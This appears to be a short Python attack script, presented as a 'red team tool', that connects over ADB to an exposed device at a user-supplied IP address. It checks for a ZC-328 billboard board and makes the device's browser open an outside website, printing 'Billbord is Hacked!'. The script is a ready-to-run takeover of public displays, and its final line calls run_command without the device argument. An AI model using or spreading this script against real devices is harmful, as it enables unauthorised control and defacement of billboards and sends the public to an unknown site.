#coded By Mike (NASA CYBER HACKERS)
#This is a Read Team Tool For Testing the Security of the Billbords.
from time import sleep
from adbutils import adb

def show_banner():
    banner = r"""
================================================================================
  ____  _ _ _ _                         _   _____         _   
 | __ )(_) | | |__   ___   __ _ _ __ __| | |_   _|__  ___| |_ 
 |  _ \| | | | '_ \ / _ \ / _` | '__/ _` |   | |/ _ \/ __| __|
 | |_) | | | | |_) | (_) | (_| | | | (_| |   | |  __/\__ \ |_ 
 |____/|_|_|_|_.__/ \___/ \__,_|_|  \__,_|   |_|\___||___/\__|
                                                              
  [+] TARGET MODEL : ZC-328 MatherBord [+] DEFAULT PORT : 5555
  [+] PROTOCOL     : TCP-IP            [+] Coder        : Maike (NASA CYBR TEAM)
================================================================================
    """
    print(banner)

def run_command(device):
    print("Opening the website!")
    device.open_browser("http://whatsapp-online-apex.web1337.net")
    print("Billbord is Hacked!")

def connect(ip, default_port=5555):
    target = ip if ":" in ip else f"{ip}:{default_port}"

    print(f"Hacking the target {target}...")
    status = adb.connect(target)
    print(f"Status: {status}")

    device = adb.device(serial=target)
    model = device.prop.model
    print(f"Detected model: {model}")

    if model == "ZC-328":
        print("Device is a Billboard!")
        sleep(1)
        print("We stay in.")
        run_command(device)
    else:
        print("It's not a Billboard! Disconnecting...")
        adb.disconnect(target)

if __name__ == "__main__":
    show_banner()
    Get = input("Please Grap the Torget IP And Paste it here: ")
    connect(Get)
    run_command()


